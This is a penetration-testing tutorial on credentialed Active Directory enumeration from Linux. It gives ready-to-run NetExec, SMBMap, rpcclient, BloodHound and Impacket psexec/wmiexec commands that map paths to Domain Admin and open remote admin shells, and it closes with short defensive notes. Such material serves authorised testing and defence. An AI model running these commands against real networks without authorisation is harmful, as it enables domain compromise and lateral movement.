---
layout: book
title: "Credentialed Enumeration from Linux"
subtitle: "With one valid domain account, pull users, groups, shares, sessions and attack paths from a Linux attack host"
permalink: /methodology/ad-enumeration/credentialed-enumeration-linux/
---

With one valid domain account you can move vertically from a low-privilege user to an admin. The goal is to understand domain users and computers, group membership, group policy objects, permissions, ACLs and trusts. Linux is a good attack host for this because the Impacket and NetExec tools run from it without touching the target's Windows tooling.

Set these shell variables once so every command below stays readable:

```bash
export DC_IP=DC_IP
export DOMAIN=CORP.LOCAL
export USER_A='USER_A'
export PASS='PASSWORD'
```

## NetExec (nxc)

NetExec (`nxc`) is the maintained successor to CrackMapExec. It works with SMB, LDAP, WinRM, MSSQL and SSH credentials. The commands below use the same flags as the older CrackMapExec tool.

| Flag | Meaning |
| --- | --- |
| `-u` | The username to authenticate as |
| `-p` | That user's password |
| `--users` | Enumerate domain users, including `badPwdCount` |
| `--groups` | Enumerate domain groups |
| `--loggedon-users` | Show users logged on to a target |
| `--shares` | List shares and your permissions on each |
| `-M spider_plus` | Recursively index the contents of a share |

Enumerate domain users. `badPwdCount` is the number of failed logins, which is essential before any password spraying:

```bash
sudo nxc smb DC_IP -u USER_A -p PASS --users
```

Enumerate domain groups:

```bash
sudo nxc smb DC_IP -u USER_A -p PASS --groups
```

Check which users are logged on to a host, which helps find where a privileged user is active:

```bash
sudo nxc smb TARGET_IP -u USER_A -p PASS --loggedon-users
```

List shares and look for READ access:

```bash
sudo nxc smb DC_IP -u USER_A -p PASS --shares
```

Search a share recursively. Output is saved as JSON:

```bash
sudo nxc smb DC_IP -u USER_A -p PASS -M spider_plus --share 'Department Shares'
```

## SMBMap

SMBMap lists shares, their permissions and the content you can reach. It can also walk a share recursively.

```bash
smbmap -u USER_A -p PASS -d CORP.LOCAL -H DC_IP
```

List only the directories in a share, without files:

```bash
smbmap -u USER_A -p PASS -d CORP.LOCAL -H DC_IP -R 'Department Shares' --dir-only
```

## rpcclient

`rpcclient` talks to MS-RPC on the DC. It can enumerate, add, change and remove AD objects, depending on your rights. A null session needs no credentials, but this page covers the authenticated case.

```bash
rpcclient -U "" -N DC_IP
```

Each user line includes a `rid:` value. The RID is the last part of the object's SID. RID 500 is always the built-in Administrator on every domain. Look up a user by RID:

```text
rpcclient $> queryuser 0x457
```

List all domain users:

```text
rpcclient $> enumdomusers
```

## Impacket

Impacket is a Python library and a set of example scripts for SMB, RPC, Kerberos and LDAP.

### psexec.py

A clone of Sysinternals PsExec. It uploads a randomly named executable to the `ADMIN$` share, registers it as a service through the Service Control Manager, and runs an interactive shell as SYSTEM over a named pipe. It is noisy: the service creation is logged and caught by most AV and EDR products.

```bash
psexec.py CORP.LOCAL/USER_B:'PASSWORD'@TARGET_IP
```

The shell lands in `C:\Windows\system32`.

### wmiexec.py

A semi-interactive shell that runs each command as a new process through WMI. It creates fewer artefacts than psexec, and the commands run as the local admin the connection used. Each command still logs a process creation event (4688), so it is not invisible.

```bash
wmiexec.py CORP.LOCAL/USER_B:'PASSWORD'@DC_IP
```

## Windapsearch

Windapsearch queries LDAP to list users, computers and groups. `--da` lists Domain Admins members. `-PU` finds privileged users, recursing through nested groups.

```bash
python3 windapsearch.py --dc-ip DC_IP -u USER_A@CORP.LOCAL -p PASS --da
python3 windapsearch.py --dc-ip DC_IP -u USER_A@CORP.LOCAL -p PASS -PU
```

## BloodHound

BloodHound uses graph theory to show relationships between AD objects and find attack paths that are hard to see in lists. It has two parts: a collector (SharpHound on Windows, or `bloodhound-python` from Linux) and a graph UI backed by Neo4j.

The collector gathers users, groups, computers, group memberships, GPOs, ACLs, domain trusts, local admin rights, sessions, RDP and WinRM access. Use `-c` to choose which data to collect.

```bash
sudo bloodhound-python -u USER_A -p PASS -ns DC_IP -d CORP.LOCAL -c all
```

Start the database, then open the UI and run the built-in query **Find shortest paths to Domain Admins**. The result shows users, groups, hosts, ACLs and GPOs that connect the account you control to Domain Admin.

```bash
sudo neo4j start
```

Common queries to run after collection:

- Find shortest paths to Domain Admins.
- Find principals with DCSync rights.
- Find computers where domain users are local admin.
- Find users with foreign domain group membership (trusts).
- Find Kerberoastable users.

Hunting cross-forest or foreign group membership needs the other domain's data as well. Collect each domain separately and load all the JSON files into the same UI.

```bash
sudo bloodhound-python -d PARTNER.LOCAL -dc DC03.PARTNER.LOCAL -c All -u USER_A@CORP.LOCAL -p PASS
```

Compress the JSON files before you upload them:

```bash
zip -r corp_bh.zip *.json
```

BloodHound needs the domain name and a nameserver that resolves it. bloodhound-python accepts names, not IP addresses, so add the domain and the DC to `/etc/resolv.conf` or pass `-ns` with the DC's address.

## Defensive notes

- Authenticated enumeration produces a lot of LDAP and SMB traffic. Watch for one host querying every user and share in a short time.
- Restrict who can read share contents and SYSVOL.
- Remove unnecessary local admin rights, and review the nested groups BloodHound reports.
